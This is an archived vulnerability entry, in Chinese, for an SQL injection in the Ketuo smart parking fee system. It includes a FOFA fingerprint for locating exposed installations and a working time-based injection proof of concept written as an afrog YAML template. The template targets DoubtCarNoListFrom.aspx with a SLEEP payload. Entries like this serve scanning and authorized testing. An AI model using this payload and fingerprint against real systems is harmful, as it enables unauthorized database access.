---
title: 'ketuo-doubt-car-no-list-from-aspx-sqli: 科拓全智能停车收费系统SQL注入漏洞'
cve: ''
severity: 高危
type: ''
vendor: ''
product: 科拓全智能停车收费系统
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/ketuo-doubt-car-no-list-from-aspx-sqli.yaml
biupoc_url: https://poc.biu.life/ti/6Z8jb67DkZZoRVSOC5TKk2Kzh_uiN6YBwbDPeDuYOMkNoScfbCC7MetqcE34DMqzDXTdvSM7yNLXDDHzc52ZhWeVa9QmNP4eHKAWECQS7TE5XpFwIWqZbTjbbYs5jHA7DftWOh3sxp4DokdvuhM1umYxsQ
references:
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E7%A7%91%E6%8B%93%E5%85%A8%E6%99%BA%E8%83%BD%E5%81%9C%E8%BD%A6%E6%94%B6%E8%B4%B9%E7%B3%BB%E7%BB%9F/%E7%A7%91%E6%8B%93%E5%85%A8%E6%99%BA%E8%83%BD%E5%81%9C%E8%BD%A6%E6%94%B6%E8%B4%B9%E7%B3%BB%E7%BB%9FDoubtCarNoListFrom.aspx%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://github.com/Sec-Fork/POC-20241008/blob/main/%E7%A7%91%E6%8B%93%E5%85%A8%E6%99%BA%E8%83%BD%E5%81%9C%E8%BD%A6%E6%94%B6%E8%B4%B9%E7%B3%BB%E7%BB%9F/%E7%A7%91%E6%8B%93%E5%85%A8%E6%99%BA%E8%83%BD%E5%81%9C%E8%BD%A6%E6%94%B6%E8%B4%B9%E7%B3%BB%E7%BB%9FDoubtCarNoListFrom.aspx%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://www.cnvd.org.cn/flaw/show/CNVD-2021-08429
- https://www.ddpoc.com/DVB-2025-9011.html
- https://avd.aliyun.com/detail?id=AVD-2024-1739824
- https://cn-sec.com/archives/3925132.html
- https://cn-sec.com/archives/3922842.html
- https://www.cnvd.org.cn/flaw/show/CNVD-2024-32523
- https://avd.aliyun.com/detail?id=AVD-2021-895240
---

# ketuo-doubt-car-no-list-from-aspx-sqli: 科拓全智能停车收费系统SQL注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/6Z8jb67DkZZoRVSOC5TKk2Kzh_uiN6YBwbDPeDuYOMkNoScfbCC7MetqcE34DMqzDXTdvSM7yNLXDDHzc52ZhWeVa9QmNP4eHKAWECQS7TE5XpFwIWqZbTjbbYs5jHA7DftWOh3sxp4DokdvuhM1umYxsQ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：科拓全智能停车收费系统
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

科拓全智能停车收费系统存在SQL注入漏洞，攻击者可利用该漏洞获取数据库敏感信息fofa: body="/KT_Css/qd_defaul.css"

## PoC

```yaml
id: ketuo-doubt-car-no-list-from-aspx-sqli

info:
  name: 科拓全智能停车收费系统SQL注入漏洞
  author: avic123
  severity: high
  verified: true
  description: |
    科拓全智能停车收费系统存在SQL注入漏洞，攻击者可利用该漏洞获取数据库敏感信息
    fofa: body="/KT_Css/qd_defaul.css"
  reference:
    - https://blog.csdn.net/weixin_42207802/article/details/139002532
  tags: ketuo,科拓,sqli
  created: 2025/03/05

rules:
  r0:
    request:
      method: POST
      path: /KT_Admin/CarCard/DoubtCarNoListFrom.aspx
      headers:
        Content-Type: application/x-www-form-urlencoded
      body: |
        start=0&limit=20&filer=1;SELECT SLEEP(5)#
    expression: |
      response.status == 200 && response.latency <= 12000 &&  response.latency >= 10000
  r1:
    request:
      method: POST
      path: /KT_Admin/CarCard/DoubtCarNoListFrom.aspx
      headers:
        Content-Type: application/x-www-form-urlencoded
      body: |
        start=0&limit=20&filer=1;SELECT SLEEP(10)#
    expression: |
      response.status == 200 && response.latency <= 22000 &&  response.latency >= 20000

expression: r0() && r1()
```

独立文件：[`pocs/2025/2025_ketuo-doubt-car-no-list-from-aspx-sqli-科拓全智能停车收费系统sql注入漏洞.yaml`](../../pocs/2025/2025_ketuo-doubt-car-no-list-from-aspx-sqli-科拓全智能停车收费系统sql注入漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/ketuo-doubt-car-no-list-from-aspx-sqli.yaml
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E7%A7%91%E6%8B%93%E5%85%A8%E6%99%BA%E8%83%BD%E5%81%9C%E8%BD%A6%E6%94%B6%E8%B4%B9%E7%B3%BB%E7%BB%9F/%E7%A7%91%E6%8B%93%E5%85%A8%E6%99%BA%E8%83%BD%E5%81%9C%E8%BD%A6%E6%94%B6%E8%B4%B9%E7%B3%BB%E7%BB%9FDoubtCarNoListFrom.aspx%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://github.com/Sec-Fork/POC-20241008/blob/main/%E7%A7%91%E6%8B%93%E5%85%A8%E6%99%BA%E8%83%BD%E5%81%9C%E8%BD%A6%E6%94%B6%E8%B4%B9%E7%B3%BB%E7%BB%9F/%E7%A7%91%E6%8B%93%E5%85%A8%E6%99%BA%E8%83%BD%E5%81%9C%E8%BD%A6%E6%94%B6%E8%B4%B9%E7%B3%BB%E7%BB%9FDoubtCarNoListFrom.aspx%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://www.cnvd.org.cn/flaw/show/CNVD-2021-08429
- https://www.ddpoc.com/DVB-2025-9011.html
- https://avd.aliyun.com/detail?id=AVD-2024-1739824
- https://cn-sec.com/archives/3925132.html
- https://cn-sec.com/archives/3922842.html
- https://www.cnvd.org.cn/flaw/show/CNVD-2024-32523
- https://avd.aliyun.com/detail?id=AVD-2021-895240
